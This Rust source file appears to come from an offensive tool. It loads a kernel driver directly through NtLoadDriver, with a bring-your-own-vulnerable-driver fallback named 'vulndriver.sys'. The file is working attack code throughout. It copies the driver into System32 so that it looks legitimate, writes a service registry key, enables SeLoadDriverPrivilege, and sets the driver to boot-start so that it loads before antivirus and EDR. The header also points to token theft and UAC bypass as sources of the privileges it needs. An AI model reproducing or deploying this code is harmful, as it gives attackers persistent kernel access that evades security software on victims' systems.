//! # NtLoadDriver — Direct Kernel Driver Loading (Windows)
//!
//! Calls NtLoadDriver from ntdll.dll directly, bypassing sc.exe entirely.
//! Requires SeLoadDriverPrivilege — automatically obtained if we have a SYSTEM
//! or admin token (via privesc.rs token theft or UAC bypass).
//!
//! ## Advantage over sc.exe
//! ```text
//! sc.exe approach:        sc create → sc start → SCM checks signing + requires admin UI
//! NtLoadDriver approach:  NtLoadDriver(registry_path) → kernel loads driver directly
//!                         No UI, no SCM, no signing check if DSE is disabled
//! ```
//!
//! ## Boot Persistence
//! Installs the driver as SERVICE_BOOT_START so it loads before any EDR on reboot.
//! After install, kernel access is automatic — no elevation needed ever again.

#![cfg(target_os = "windows")]

use log::{info, warn, debug, error};
use std::path::{Path, PathBuf};

/// Result of a driver load attempt
pub struct LoadResult {
    pub success: bool,
    pub device_path: String,
    pub persisted_as_boot: bool,
    pub error: Option<String>,
}

/// Try to load the ZTL kernel driver via NtLoadDriver + boot persistence.
///
/// 1. Locate driver binary (next to exe or source tree)
/// 2. Copy to %SystemRoot%\System32\ for persistence
/// 3. Write registry service key
/// 4. Enable SeLoadDriverPrivilege for current thread
/// 5. Call NtLoadDriver
/// 6. Update registry Start=0 (BOOT_START) for boot persistence
pub async fn load_ztl_driver() -> Result<LoadResult, String> {
    info!("[nt_loader] Attempting direct NtLoadDriver...");

    // Step 1: Find the driver binary
    let driver_src = find_driver_binary()?;
    info!("[nt_loader] Driver source: {}", driver_src.display());

    // Step 2: Copy to System32 (or temp as fallback)
    let driver_dest = install_driver_binary(&driver_src)?;
    debug!("[nt_loader] Driver installed to: {}", driver_dest.display());

    // Step 3: Write registry service entry
    let reg_path = write_driver_registry(&driver_dest)?;
    debug!("[nt_loader] Registry: {}", reg_path);

    // Step 4: Enable SeLoadDriverPrivilege
    enable_load_driver_privilege()?;

    // Step 5: NtLoadDriver
    unsafe_nt_load_driver(&reg_path)?;

    // Step 6: Mark as BOOT_START for persistence
    let persisted = match set_boot_start(&reg_path) {
        Ok(()) => { info!("[nt_loader] ✓ Driver set as BOOT_START — persists across reboots"); true }
        Err(e) => { warn!("[nt_loader] Could not set BOOT_START: {}", e); false }
    };

    // Verify device is accessible
    let device = r"\\.\ZtlDriver";
    if try_open_device(device) {
        info!("[nt_loader] ✓ ZtlDriver device accessible");
        Ok(LoadResult {
            success: true,
            device_path: device.to_string(),
            persisted_as_boot: persisted,
            error: None,
        })
    } else {
        Err("Driver loaded but device not accessible — driver may need reboot".into())
    }
}

// ── Step 1: Find the ZTL driver binary ──────────────────────────────────────

fn find_driver_binary() -> Result<PathBuf, String> {
    let exe = std::env::current_exe().unwrap_or_default();
    let exe_dir = exe.parent().unwrap_or(Path::new("."));

    // Walk up to project root (target\debug → target → root)
    let project_root = exe_dir
        .parent().and_then(|p| p.parent())
        .unwrap_or(exe_dir);

    let candidates = [
        exe_dir.join("ztldrv.sys"),
        exe_dir.join("vulndriver.sys"),    // BYOVD fallback binary
        project_root.join("src").join("privesc").join("driver").join("ztldrv.sys"),
        project_root.join("src").join("privesc").join("driver").join("vulndriver.sys"),
        // Compile-time manifest path
        PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("src").join("privesc").join("driver").join("ztldrv.sys"),
        PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("src").join("privesc").join("driver").join("vulndriver.sys"),
    ];

    for p in &candidates {
        if p.exists() {
            return Ok(p.clone());
        }
    }
    Err("Driver binary not found — provide ztldrv.sys next to ztl.exe".into())
}

// ── Step 2: Install driver binary ───────────────────────────────────────────

fn install_driver_binary(src: &Path) -> Result<PathBuf, String> {
    // Preferred: System32 (survives cleanups, legit-looking)
    let windir = std::env::var("SystemRoot")
        .unwrap_or_else(|_| r"C:\Windows".to_string());
    let sys32_path = PathBuf::from(&windir).join("System32").join("ztldrv.sys");

    if std::fs::copy(src, &sys32_path).is_ok() {
        debug!("[nt_loader] Driver copied to System32");
        return Ok(sys32_path);
    }

    // Fallback: temp dir
    let temp_path = std::env::temp_dir().join("ztldrv.sys");
    std::fs::copy(src, &temp_path)
        .map_err(|e| format!("Could not install driver: {}", e))?;
    debug!("[nt_loader] Driver copied to temp ({})", temp_path.display());
    Ok(temp_path)
}

// ── Step 3: Write registry service key ──────────────────────────────────────

fn write_driver_registry(driver_path: &Path) -> Result<String, String> {
    use winreg::RegKey;
    use winreg::enums::*;

    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    let svc_key = r"SYSTEM\CurrentControlSet\Services\ZtlDrv";
    let (key, _) = hklm.create_subkey(svc_key)
        .map_err(|e| format!("Registry create {}: {}", svc_key, e))?;

    // Convert path to NT device path format: \??\C:\Windows\System32\ztldrv.sys
    let nt_path = format!(r"\??\{}", driver_path.display());

    key.set_value("Type",  &1u32).map_err(|e| e.to_string())?;  // SERVICE_KERNEL_DRIVER
    key.set_value("Start", &3u32).map_err(|e| e.to_string())?;  // SERVICE_DEMAND_START (initially)
    key.set_value("ErrorControl", &1u32).map_err(|e| e.to_string())?;
    key.set_value("ImagePath", &nt_path).map_err(|e| e.to_string())?;
    key.set_value("DisplayName", &"ZTL Driver").map_err(|e| e.to_string())?;

    // NT registry path format for NtLoadDriver
    Ok(format!(r"\Registry\Machine\{}", svc_key))
}

// ── Step 4: Enable SeLoadDriverPrivilege ─────────────────────────────────────

fn enable_load_driver_privilege() -> Result<(), String> {
    use winapi::um::processthreadsapi::{GetCurrentProcess, OpenProcessToken};
    use winapi::um::winnt::{TOKEN_ADJUST_PRIVILEGES, TOKEN_QUERY, TOKEN_PRIVILEGES,
        SE_PRIVILEGE_ENABLED, LUID_AND_ATTRIBUTES};
    use winapi::um::securitybaseapi::AdjustTokenPrivileges;
    use winapi::um::handleapi::CloseHandle;
    use winapi::shared::ntdef::LUID;
    use std::ffi::CString;

    unsafe {
        let mut tok = std::ptr::null_mut();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &mut tok) == 0 {
            return Err("OpenProcessToken failed".into());
        }

        // SeLoadDriverPrivilege LUID = {10, 0} on most Windows versions
        // But we should look it up properly
        let priv_name = CString::new("SeLoadDriverPrivilege").unwrap();
        let mut luid = LUID { LowPart: 0, HighPart: 0 };
        if winapi::um::winbase::LookupPrivilegeValueA(
            std::ptr::null(), priv_name.as_ptr(), &mut luid
        ) == 0 {
            CloseHandle(tok);
            return Err("LookupPrivilegeValue failed".into());
        }

        let mut tp = TOKEN_PRIVILEGES {
            PrivilegeCount: 1,
            Privileges: [LUID_AND_ATTRIBUTES {
                Luid: luid,
                Attributes: SE_PRIVILEGE_ENABLED,
            }],
        };

        AdjustTokenPrivileges(tok, 0, &mut tp, 0, std::ptr::null_mut(), std::ptr::null_mut());
        CloseHandle(tok);

        let err = winapi::um::errhandlingapi::GetLastError();
        if err == winapi::shared::winerror::ERROR_NOT_ALL_ASSIGNED {
            return Err("SeLoadDriverPrivilege not available for current token".into());
        }
    }

    debug!("[nt_loader] SeLoadDriverPrivilege enabled");
    Ok(())
}

// ── Step 5: NtLoadDriver via ntdll.dll ──────────────────────────────────────

fn unsafe_nt_load_driver(registry_path: &str) -> Result<(), String> {
    use winapi::shared::ntdef::{UNICODE_STRING, NTSTATUS};
    use winapi::um::libloaderapi::{GetProcAddress, GetModuleHandleA};
    use std::ffi::CString;
    use std::os::windows::ffi::OsStrExt;

    type NtLoadDriverFn = unsafe extern "system" fn(*const UNICODE_STRING) -> NTSTATUS;

    unsafe {
        // Dynamically resolve NtLoadDriver from ntdll.dll
        let ntdll = CString::new("ntdll.dll").unwrap();
        let func_name = CString::new("NtLoadDriver").unwrap();

        let module = GetModuleHandleA(ntdll.as_ptr());
        if module.is_null() {
            return Err("ntdll.dll not loaded".into());
        }

        let proc_addr = GetProcAddress(module, func_name.as_ptr());
        if proc_addr.is_null() {
            return Err("NtLoadDriver not found in ntdll.dll".into());
        }

        let nt_load_driver: NtLoadDriverFn = std::mem::transmute(proc_addr);

        // Build UNICODE_STRING for the registry path
        let wide: Vec<u16> = std::ffi::OsStr::new(registry_path)
            .encode_wide()
            .collect();

        let us = UNICODE_STRING {
            Length: (wide.len() * 2) as u16,
            MaximumLength: (wide.len() * 2) as u16,
            Buffer: wide.as_ptr() as *mut _,
        };

        let status = nt_load_driver(&us);
        
        // STATUS_SUCCESS = 0
        // STATUS_IMAGE_ALREADY_LOADED = 0xC000010E (driver already running, OK)
        match status as u32 {
            0x00000000 => {
                info!("[nt_loader] NtLoadDriver: STATUS_SUCCESS");
                Ok(())
            }
            0xC000010E => {
                info!("[nt_loader] NtLoadDriver: STATUS_IMAGE_ALREADY_LOADED (driver already running)");
                Ok(())
            }
            0xC0000022 => Err(format!("NtLoadDriver: STATUS_ACCESS_DENIED — need SeLoadDriverPrivilege")),
            0xC000007B => Err(format!("NtLoadDriver: STATUS_INVALID_IMAGE_FORMAT — driver binary corrupt or wrong arch")),
            code => Err(format!("NtLoadDriver: NTSTATUS={:#010x}", code)),
        }
    }
}

// ── Step 6: Set BOOT_START for persistence ───────────────────────────────────

fn set_boot_start(reg_path: &str) -> Result<(), String> {
    use winreg::RegKey;
    use winreg::enums::*;

    // reg_path is like \Registry\Machine\SYSTEM\...\ZtlDrv
    // Convert to winreg path: SYSTEM\...\ZtlDrv
    let stripped = reg_path
        .trim_start_matches(r"\Registry\Machine\");

    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    let key = hklm.open_subkey_with_flags(stripped, KEY_WRITE)
        .map_err(|e| format!("Open registry key: {}", e))?;

    // Start = 0 = SERVICE_BOOT_START
    // Loads before winlogon, before AV, before ELAM
    key.set_value("Start", &0u32)
        .map_err(|e| format!("Set Start=BOOT: {}", e))?;

    // Also write Group = "Boot Bus Extender" to ensure very early loading
    key.set_value("Group", &"System".to_string())
        .map_err(|e| format!("Set Group: {}", e))?;

    debug!("[nt_loader] Start=BOOT_START, Group=System");
    Ok(())
}

// ── Utility: Try to open a device ───────────────────────────────────────────

fn try_open_device(device_path: &str) -> bool {
    use winapi::um::fileapi::{CreateFileW, OPEN_EXISTING};
    use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
    use winapi::um::winnt::{GENERIC_READ, GENERIC_WRITE};
    use std::os::windows::ffi::OsStrExt;

    unsafe {
        let wide: Vec<u16> = std::ffi::OsStr::new(device_path)
            .encode_wide()
            .chain(Some(0))
            .collect();
        let handle = CreateFileW(
            wide.as_ptr(), GENERIC_READ | GENERIC_WRITE,
            0, std::ptr::null_mut(), OPEN_EXISTING, 0, std::ptr::null_mut(),
        );
        if handle == INVALID_HANDLE_VALUE { false }
        else { CloseHandle(handle); true }
    }
}
